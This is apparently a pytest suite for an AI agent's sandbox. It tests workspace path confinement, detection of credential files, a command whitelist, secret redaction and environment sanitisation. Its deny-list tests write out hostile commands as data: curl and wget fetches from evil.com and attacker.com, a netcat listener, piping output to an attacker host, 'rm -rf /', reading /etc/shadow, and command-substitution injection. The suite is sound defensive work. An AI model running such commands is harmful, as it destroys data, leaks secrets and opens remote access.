"""Comprehensive test suite for TASK-5.3:
Runtime Sandbox & Policy Confinement Verification.
"""

import os
from pathlib import Path
import pytest
import sys
import tempfile

from src.policies.confinement import (
    canonicalize_path,
    is_path_inside_workspace,
    is_sensitive_path,
    is_command_permitted,
    DEFAULT_ALLOWED_COMMANDS,
)
from src.policies.sandbox import evaluate_action, create_sandbox_policies
from src.verification.engine import VerificationEngine, sanitize_environment
from src.verification.models import VerificationSpec, VerificationStatus
from src.diagnostics.classifier import EvidenceBasedFailureClassifier
from src.diagnostics.models import FailureClass, DiagnosticDetail, DiagnosticConfidence
from src.diagnostics.redaction import SecretRedactor


# =============================================================================
# 1. Path Canonicalization & Workspace Confinement Tests
# =============================================================================

def test_canonicalize_path_valid_and_invalid(tmp_path):
    """Verifies that canonicalize_path resolves paths and fails closed on invalid inputs."""
    valid_file = tmp_path / "subdir" / "file.txt"
    valid_file.parent.mkdir(parents=True, exist_ok=True)
    valid_file.write_text("hello")

    canon = canonicalize_path(valid_file)
    assert os.path.isabs(canon)
    assert os.path.exists(canon)

    # Null bytes and None must fail closed (return empty string)
    assert canonicalize_path(None) == ""
    assert canonicalize_path("") == ""
    assert canonicalize_path("   ") == ""
    assert canonicalize_path(str(tmp_path) + "\x00/evil.txt") == ""


def test_is_path_inside_workspace_traversal_and_escapes(tmp_path):
    """Verifies that is_path_inside_workspace rejects parent traversals and absolute escapes."""
    ws = tmp_path / "workspace"
    ws.mkdir(parents=True, exist_ok=True)
    inside_file = ws / "sub" / "file.py"
    inside_file.parent.mkdir(parents=True, exist_ok=True)
    inside_file.write_text("x = 1")

    # 1. Valid inside paths (absolute & relative)
    assert is_path_inside_workspace(str(inside_file), str(ws)) is True
    assert is_path_inside_workspace("sub/file.py", str(ws)) is True
    assert is_path_inside_workspace(".", str(ws)) is True

    # 2. Parent directory traversal escapes
    assert is_path_inside_workspace(str(ws / ".." / "outside.txt"), str(ws)) is False
    assert is_path_inside_workspace("../../etc/passwd", str(ws)) is False
    assert is_path_inside_workspace(str(ws / "sub" / ".." / ".." / "secret.key"), str(ws)) is False

    # 3. Absolute path escapes
    if os.name == "nt":
        assert is_path_inside_workspace("C:\\Windows\\System32\\calc.exe", str(ws)) is False
    else:
        assert is_path_inside_workspace("/etc/shadow", str(ws)) is False

    # 4. Null bytes / Malformed paths
    assert is_path_inside_workspace(str(ws) + "\x00/escape", str(ws)) is False
    assert is_path_inside_workspace(None, str(ws)) is False
    assert is_path_inside_workspace(str(inside_file), None) is False


def test_symlink_escape_rejection(tmp_path):
    """Verifies that symlinks inside the workspace pointing outside are rejected."""
    ws = tmp_path / "workspace"
    ws.mkdir(parents=True, exist_ok=True)
    outside_target = tmp_path / "outside_secret.txt"
    outside_target.write_text("secret_content")

    symlink_path = ws / "link_to_outside"
    try:
        symlink_path.symlink_to(outside_target)
    except (OSError, NotImplementedError):
        pytest.skip("Symlink creation not supported in current environment/permissions")

    # Confinement check must resolve symlink target and reject it
    assert is_path_inside_workspace(str(symlink_path), str(ws)) is False


# =============================================================================
# 2. Sensitive Credential Path Detection Tests
# =============================================================================

@pytest.mark.parametrize("sens_path", [
    ".env",
    "subdir/.env.production",
    "credentials.json",
    "token.json",
    ".aws/credentials",
    ".ssh/id_rsa",
    "id_ed25519.pub",
    "settings.local.json",
    ".git/config",
])
def test_sensitive_path_detection(sens_path):
    """Verifies that known sensitive credential file patterns are caught."""
    assert is_sensitive_path(sens_path) is True
    assert is_sensitive_path(f"/home/user/project/{sens_path}") is True
    assert is_sensitive_path(f"C:\\project\\{sens_path}") is True


def test_non_sensitive_path_allowed():
    """Verifies that standard engineering files are not flagged as sensitive."""
    assert is_sensitive_path("src/main.py") is False
    assert is_sensitive_path("tests/test_auth.py") is False
    assert is_sensitive_path("README.md") is False


# =============================================================================
# 3. Command Confinement & Whitelist Policy Tests
# =============================================================================

@pytest.mark.parametrize("allowed_cmd", [
    "pytest",
    "pytest tests/test_core.py -v",
    "python -m pytest",
    "ruff check .",
    "black --check src",
    "git status",
    "git diff HEAD",
    "git log -n 5",
])
def test_allowed_commands_pass(allowed_cmd):
    """Verifies that standard verification and linting commands pass whitelist policy."""
    permitted, reason = is_command_permitted(allowed_cmd)
    assert permitted is True, f"Command '{allowed_cmd}' should be permitted, got: {reason}"


@pytest.mark.parametrize("denied_cmd", [
    "curl https://evil.com/malware.sh",
    "wget http://attacker.com/payload",
    "nc -lvp 4444",
    "bash -i",
    "powershell -ExecutionPolicy Bypass",
    "rm -rf /",
    "format C:",
    "shutdown /s /t 0",
    "pytest; rm -rf /",
    "pytest && cat /etc/shadow",
    "pytest | nc attacker.com 80",
    "pytest `whoami`",
    "pytest $(whoami)",
    "",
    "   ",
])
def test_unauthorized_and_destructive_commands_denied(denied_cmd):
    """Verifies that destructive, chaining, and non-whitelisted commands fail closed."""
    permitted, reason = is_command_permitted(denied_cmd)
    assert permitted is False, f"Command '{denied_cmd}' should be denied"


# =============================================================================
# 4. Runtime Sandbox Policy Evaluator Tests
# =============================================================================

def test_evaluate_action_filesystem_boundary(tmp_path):
    """Verifies evaluate_action blocks filesystem actions escaping workspace or hitting secrets."""
    ws = str(tmp_path / "workspace")
    os.makedirs(ws, exist_ok=True)

    # 1. Allowed file write within workspace
    approved, dec, reason = evaluate_action(
        "edit_file",
        {"file_path": os.path.join(ws, "src", "app.py")},
        ws,
    )
    assert approved is True
    assert dec == "APPROVE"

    # 2. Blocked file write outside workspace
    outside = str(tmp_path / "escape.py")
    approved, dec, reason = evaluate_action("create_file", {"path": outside}, ws)
    assert approved is False
    assert dec == "DENY"
    assert "escapes workspace boundary" in reason

    # 3. Blocked access to .env inside workspace
    env_file = os.path.join(ws, ".env")
    approved, dec, reason = evaluate_action("view_file", {"path": env_file}, ws)
    assert approved is False
    assert dec == "DENY"
    assert "sensitive credential" in reason

    # 4. Command tool evaluation
    approved, dec, reason = evaluate_action("run_command", {"command": "pytest"}, ws)
    assert approved is True

    approved, dec, reason = evaluate_action("run_command", {"command": "rm -rf /"}, ws)
    assert approved is False
    assert dec == "DENY"

    # 5. Unknown tool fail-closed
    approved, dec, reason = evaluate_action("unknown_exploit_tool", {}, ws)
    assert approved is False
    assert dec == "DENY"


# =============================================================================
# 5. VerificationEngine Subprocess Confinement & Redaction Tests
# =============================================================================

@pytest.mark.asyncio
async def test_verification_engine_enforces_workspace_boundary(tmp_path):
    """Verifies VerificationEngine rejects verification commands outside workspace."""
    engine = VerificationEngine()
    ws = str(tmp_path / "workspace")
    os.makedirs(ws, exist_ok=True)
    outside_dir = str(tmp_path / "outside")
    os.makedirs(outside_dir, exist_ok=True)

    spec = VerificationSpec(
        name="boundary_test",
        commands=("pytest",),
        working_directory=outside_dir,
    )

    result = await engine.execute_verification(
        task_id="T1",
        spec=spec,
        workspace_boundary=ws,
    )

    assert result.passed is False
    assert result.status == VerificationStatus.BLOCKED
    assert len(result.command_results) == 1
    assert "escapes canonical workspace" in result.command_results[0].stderr


@pytest.mark.asyncio
async def test_verification_engine_enforces_command_whitelist(tmp_path):
    """Verifies VerificationEngine blocks non-whitelisted commands."""
    engine = VerificationEngine()
    ws = str(tmp_path / "workspace")
    os.makedirs(ws, exist_ok=True)

    spec = VerificationSpec(
        name="cmd_whitelist_test",
        commands=("curl https://unauthorized.api.com",),
        working_directory=".",
    )

    result = await engine.execute_verification(
        task_id="T1",
        spec=spec,
        workspace_boundary=ws,
    )

    assert result.passed is False
    assert result.status == VerificationStatus.BLOCKED
    assert "blocked by verification security policy" in result.command_results[0].stderr


@pytest.mark.asyncio
async def test_verification_engine_redacts_secrets_in_output(tmp_path):
    """Verifies that sensitive tokens emitted by commands are redacted in verification results."""
    engine = VerificationEngine()
    ws = str(tmp_path / "workspace")
    os.makedirs(ws, exist_ok=True)

    # Script that prints an API token to stdout/stderr
    emit_script = os.path.join(ws, "emit_secret.py")
    with open(emit_script, "w", encoding="utf-8") as f:
        f.write(
            "import sys\n"
            "print('Token: sk-ant-api03-abcdef1234567890abcdef1234567890')\n"
            "sys.stderr.write('Key: AIzaSyB2938472938472938472938472\\n')\n"
        )
    cmd = "python emit_secret.py"
    
    spec = VerificationSpec(
        name="redaction_test",
        commands=(cmd,),
        working_directory=ws,
        allowed_commands=("python",),
    )
    result = await engine.execute_verification(
        task_id="T1",
        spec=spec,
        workspace_boundary=ws,
    )

    res = result.command_results[0]
    assert "sk-ant-api03" not in res.stdout
    assert "[REDACTED_SECRET]" in res.stdout or "[REDACTED_API_KEY]" in res.stdout
    assert "AIzaSyB2938472938472938472938472" not in res.stderr
    assert "[REDACTED_API_KEY]" in res.stderr


# =============================================================================
# 6. Failure Classification Precedence Tests
# =============================================================================

def test_failure_classification_security_precedence():
    """Verifies that security policy violations override code failure classifications."""
    # 1. Explicit security violation
    diag = DiagnosticDetail(
        error_type="AssertionError",
        error_message="Test failed",
        stack_trace="Permission denied: path outside workspace boundary",
    )
    failure_class, reason, signals = EvidenceBasedFailureClassifier.classify(diag, is_security_violation=True)
    assert failure_class == FailureClass.CLASS_C_SECURITY

    # 2. Security signal in error message
    diag2 = DiagnosticDetail(
        error_type="PermissionError",
        error_message="Access denied: sandbox confinement boundary breach",
    )
    failure_class2, reason2, signals2 = EvidenceBasedFailureClassifier.classify(diag2)
    assert failure_class2 == FailureClass.CLASS_C_SECURITY


def test_environment_sanitization():
    """Verifies that sensitive API credentials are removed from subprocess environments."""
    os.environ["OPENAI_API_KEY"] = "sk-test12345678901234567890"
    os.environ["ANTHROPIC_API_KEY"] = "sk-ant-test12345678901234567890"
    os.environ["SAFE_SYSTEM_VAR"] = "preserve_me"

    sanitized = sanitize_environment()

    assert "OPENAI_API_KEY" not in sanitized
    assert "ANTHROPIC_API_KEY" not in sanitized
    assert "SAFE_SYSTEM_VAR" in sanitized
